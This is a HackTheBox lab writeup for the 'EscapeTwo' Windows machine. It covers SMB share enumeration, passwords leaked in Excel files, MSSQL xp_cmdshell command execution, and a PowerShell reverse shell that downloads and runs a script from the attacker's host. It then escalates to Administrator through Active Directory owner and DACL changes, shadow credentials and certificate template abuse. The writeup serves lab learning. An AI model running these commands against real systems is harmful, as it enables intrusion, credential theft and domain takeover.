---
title: "EscapeTwo HackTheBox Writeup: SMB, MSSQL and Active Directory Enumeration"
description: >-
  EscapeTwo HackTheBox Easy Windows machine writeup covering SMB Enumeration,
  Information Password Leakage (zip, Excel file), MSSQL (Microsoft SQL)
  Exploitation RCE, BloodHund Enumeration, with practica
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - escapetwo
  - smb-enumeration
  - information-password-leakage-zip-excel-file
  - mssql-microsoft-sql-exploitation-rce
  - bloodhund-enumeration
  - writeowner-ca-svc-user-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# EscapeTwo

{% embed url="https://app.hackthebox.com/machines/642" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration
* Information Password Leakage (zip, Excel file)
* MSSQL (Microsoft SQL) Exploitation RCE
* BloodHund Enumeration
* WriteOwner CA/\_SVC User (Privilege Escalation)
{% endhint %}

In this Windows environment penetration test, we have the following credentials:

* username: `rose`
* password: `KxEPkKe6R8su`

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/{1C6BA14D-DD50-4D49-9B51-24A06653C7EA}.png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/{1C6BA14D-DD50-4D49-9B51-24A06653C7EA}.png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.51 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{1A179949-EA1B-449E-9AFF-760622D5C811}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Using the extractPorts function to in a concise format display open ports and copy them into the `(53,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,47001,49664,49665,49666,49667,49685,49686,49689,49694,49716,49737,49804)` clipboard

<figure><img src="../../../.gitbook/assets/image (2719).png" alt=""><figcaption></figcaption></figure>

Port Version Scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,47001,49664,49665,49666,49667,49685,49686,49689,49694,49716,49737,49804 10.10.11.51 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2720).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2721).png" alt=""><figcaption></figcaption></figure>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/image (2722).png" alt="" width="563"><figcaption></figcaption></figure>

### Port 445 - SMB

**Validate the user with CrackMapExec**

We confirm that the `rose` user exists on the domain controller (DC):

```bash
crackmapexec smb 10.10.11.51 -u 'rose' -p 'KxEPkKe6R8su'
```

<figure><img src="../../../.gitbook/assets/image (2723).png" alt=""><figcaption></figcaption></figure>

**Exploration of SMB shares**

We list accessible shares with the `--shares` command:

```bash
crackmapexec smb 10.10.11.51 -u 'rose' -p 'KxEPkKe6R8su' --shares
```

**Result**: Two interesting folders are visible:

* `Users`
* `Accounting Department`

<figure><img src="../../../.gitbook/assets/image (2724).png" alt=""><figcaption></figcaption></figure>

/_/_ Connect to SMB sharing with smbclient/_/_

We access **Accounting Department**:

```bash
smbclient '//10.10.11.51/Accounting Department' -U rose
```

In this directory, we recover two Excel files:

```powershell
get accounting_2024.xlsx
get accounts.xlsx
```

<figure><img src="../../../.gitbook/assets/image (2726).png" alt=""><figcaption></figcaption></figure>

**File format identification**

With the `file` command, we determine that these files are actually ZIP archives.

<figure><img src="../../../.gitbook/assets/image (2727).png" alt=""><figcaption></figcaption></figure>

**ZIP file extraction**

We decompress the recovered files:

<figure><img src="../../../.gitbook/assets/image (2728).png" alt=""><figcaption></figcaption></figure>

**Search for sensitive information**

We filter the extracted files to find information containing the keyword **password**:

```bash
find . -type f -name "*.txt" -exec grep -iH "password" {} +
```

<figure><img src="../../../.gitbook/assets/image (2729).png" alt=""><figcaption></figcaption></figure>

**Result**: A file named `shareStrings.xml` contains a list of users and passwords.

<img src="../../../.gitbook/assets/file.excalidraw (2).svg" alt="" class="gitbook-drawing">

<table><thead><tr><th width="141">First Name</th><th width="135">Last Name</th><th width="174">Email</th><th width="107">Username</th><th>Password</th></tr></thead><tbody><tr><td>Angela</td><td>Martin</td><td>angela@sequel.htb</td><td>angela</td><td>0fwz7Q4mSpurIt99</td></tr><tr><td>Oscar</td><td>Martinez</td><td>oscar@sequel.htb</td><td>oscar</td><td>86LxLBMgEWaKUnBG</td></tr><tr><td>Kevin</td><td>Malone</td><td>kevin@sequel.htb</td><td>kevin</td><td>Md9Wlq1E5bZnVDVo</td></tr><tr><td></td><td></td><td>sa@sequel.htb</td><td>sa</td><td>MSSQLP@ssw0rd!</td></tr></tbody></table>

**Test IDs with CrackMapExec**

We use recovered credentials to validate accounts:

```bash
crackmapexec smb 10.10.11.51 -u 'angela' -p '0fwz7Q4mSpurIt99'
crackmapexec smb 10.10.11.51 -u 'oscar' -p '86LxLBMgEWaKUnBG'
crackmapexec smb 10.10.11.51 -u 'kevin' -p 'Md9Wlq1E5bZnVDVo'
crackmapexec smb 10.10.11.51 -u 'sa' -p 'MSSQLP@ssw0rd!'
```

**Result**: Only the `oscar` user is valid.

<figure><img src="../../../.gitbook/assets/image (2730).png" alt=""><figcaption></figcaption></figure>

## Exploitation MSSQL (Microsoft SQL)

**Port 1433 (MSSQL)**

Port 1433 is open, which indicates that a Microsoft SQL server is listening. We will test the connections with the different users recovered previously.

<figure><img src="../../../.gitbook/assets/{5DAC77A9-4CF2-4701-A954-52F22B15CFB8}.png" alt=""><figcaption></figcaption></figure>

**MSSQL connection test**

We use `mssqlclient.py` to try to connect:

```bash
mssqlclient.py sequel.htb/angela@10.10.11.51
mssqlclient.py sequel.htb/oscar@10.10.11.51
mssqlclient.py sequel.htb/kevin@10.10.11.51
```

<figure><img src="../../../.gitbook/assets/image (2731).png" alt=""><figcaption></figcaption></figure>

**Result**: Only the user `sa` works.

```bash
mssqlclient.py sequel.htb/sa@10.10.11.51
```

<figure><img src="../../../.gitbook/assets/image (2732).png" alt=""><figcaption></figcaption></figure>

### Reverse Shell via MSSQL

**Enable command execution**

To execute system commands, we activate `xp_cmdshell`:

```sql
enable_xp_cmdshell
```

We then test with a simple command, like `ipconfig`:

```sql
xp_cmdshell ipconfig
```

<figure><img src="../../../.gitbook/assets/image (2733).png" alt=""><figcaption></figcaption></figure>

**Preparation of listening on our machine**

We're launching a headphone at port 4444:

```bash
rlwrap nc -nvlp 4444
```

**Download a PowerShell script**

We are preparing a PowerShell script called `PS.ps1` that includes a shell reverse command. At the end of the script, we add the following line:

{% embed url="https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1" %}

At the end of the script, we add the following line:

```bash
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.30 -Port 4444
```

We host this script on a local web server:

```bash
python3 -m http.server 80
```

**Execution of reverse shell**

From the MSSQL server, we execute the following command to download and run the PowerShell script:

```sql
xp_cmdshell powershell -NoP -NonI -Command "iex (New-Object Net.WebClient).DownloadString(''http://10.10.14.30/PS.ps1'')"
```

<figure><img src="../../../.gitbook/assets/image (2734).png" alt=""><figcaption></figcaption></figure>

## Pivoting User Ryan

**Discovered new credentials**

By exploring the system, we discover a directory named **SQL2019** at the root. Inside, we find the following credentials:

* Username : `ryan`
* Password: `WqSZAF6CysDQbGb3`

<figure><img src="../../../.gitbook/assets/image (2735).png" alt=""><figcaption></figcaption></figure>

**Validation of IDs with CrackMapExec**

We check if these credentials are valid:

```bash
crackmapexec smb 10.10.11.51 -u 'sql_svc' -p 'WqSZAF6CysDQbGb3'
```

<figure><img src="../../../.gitbook/assets/{AD153988-E170-46EE-AF57-EF695FA69257}.png" alt=""><figcaption></figcaption></figure>

By exploring shared directories, we identify a user named `ryan`. We test the same credentials as for `sql_svc`:

<figure><img src="../../../.gitbook/assets/image (2736).png" alt=""><figcaption></figcaption></figure>

**Result**: Identifiers also work for the user `ryan`.

```bash
crackmapexec smb 10.10.11.51 -u 'ryan' -p 'WqSZAF6CysDQbGb3'
```

<figure><img src="../../../.gitbook/assets/{FD4F3BF9-C2FB-4408-9EFA-37C6CF9291E6}.png" alt=""><figcaption></figcaption></figure>

Evil-winrm

```bash
evil-winrm -i 10.10.11.51 -u 'ryan' -p 'WqSZAF6CysDQbGb3'
```

<figure><img src="../../../.gitbook/assets/image (2791).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (796).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### BloodHund-python Enumeration

Command used:

```bash
bloodhound-python -u "ryan" -p "WqSZAF6CysDQbGb3" -d sequel.htb -ns 10.10.11.51 -c All
```

<figure><img src="../../../.gitbook/assets/image (2787).png" alt=""><figcaption></figcaption></figure>

## WriteOwner:

**Observation :**/ The **Ryan** user has the `WriteOwner` authorization in the **CA/ SVC** account, which is also the certificate issuer. This means that we can modify the account owner **CA/ SVC** to associate **Ryan**.

<figure><img src="../../../.gitbook/assets/image (2788).png" alt=""><figcaption></figcaption></figure>

### Take control of CA/\_SVC with BloodyAD

#### Change of account owner

{% code overflow="wrap" %}
```bash
bloodyAD --host '10.10.11.51' -d 'sequel.htb' -u 'ryan' -p 'WqSZAF6CysDQbGb3' set owner 'ca_svc' 'ryan'
```
{% endcode %}

The command uses BloodyAD to modify the owner of **CA/ SVC** and define it on **Ryan**. As owner, **Ryan** can now change the authorities associated with the account.

### Modify permissions with Dacledit

#### Give full permission to Ryan

{% code overflow="wrap" %}
```bash
dacledit.py -action write -rights FullControl -principal ryan -target ca_svc sequel.htb/ryan:WqSZAF6CysDQbGb3
```
{% endcode %}

This command modifies the **DACL** (Discretionary Access Control List) of the **CA/ SVC** account to give total control to **Ryan**. This allows Ryan to reset the password or manipulate authentication keys.

<figure><img src="../../../.gitbook/assets/image (2795).png" alt=""><figcaption></figcaption></figure>

### Shadow Credentials Extraction

#### Generate and recover NT hash print

{% code overflow="wrap" %}
```bash
certipy shadow auto -u 'ryan@sequel.htb' -p "WqSZAF6CysDQbGb3" -account 'ca_svc' -dc-ip '10.10.11.51' -target dc01.sequel.htb -ns 10.10.11.51
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2793).png" alt=""><figcaption></figcaption></figure>

NT hash for **CA/\_SVC**: `3b181b914e7a9d5508ea1e20bc2b7fce`

The **Certipy** command generates an identification key for **CA/ SVC**, enabling certificate-based authentication. A `.ccache` file is also generated, which facilitates Kerberos-based attacks.

### Modification of the model certificate

#### Adjust the DunderMifflinAuthentication model

{% code overflow="wrap" %}
```bash
KRB5CCNAME=$PWD/ca_svc.ccache certipy template  -k -template DunderMifflinAuthentication  -target dc01.sequel.htb -dc-ip 10.10.11.51
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2794).png" alt=""><figcaption></figcaption></figure>

This command modifies the **DunderMifflinAuthentication** certificate template to allow the issuance of certificates with high privileges.

### Issuing a certificate for the administrator

#### Request a certificate for impersonation

{% code overflow="wrap" %}
```bash
certipy req -u ca_svc -hashes '3b181b914e7a9d5508ea1e20bc2b7fce' -ca sequel-DC01-CA -target dc01.sequel.htb -dc-ip 10.10.11.51 -template DunderMifflinAuthentication -upn Administrator@sequel.htb -ns 10.10.11.51 -dns 10.10.11.51
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2796).png" alt=""><figcaption></figcaption></figure>

This command requires a certificate on behalf of the Administrator (`Administrator@sequel.htb`), allowing usurping the identity of this account.

### Authentication as Administrator

#### Use of the certificate to authenticate

```bash
certipy auth -pfx administrator_10.pfx -dc-ip 10.10.11.51
```

<figure><img src="../../../.gitbook/assets/image (2797).png" alt=""><figcaption></figcaption></figure>

**NTLMv2 Hash :** `7a8d4e04986afa8ed4060f75e5a0b3ff`

```bash
 evil-winrm -i 10.10.11.51 -u administrator -H "7a8d4e04986afa8ed4060f75e5a0b3ff"
```

<figure><img src="../../../.gitbook/assets/image (2798).png" alt=""><figcaption></figcaption></figure>

This command authenticates as Administrator with the previously obtained certificate and recovers the NTLM hash.

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2799).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2800).png" alt="" width="500"><figcaption></figcaption></figure>
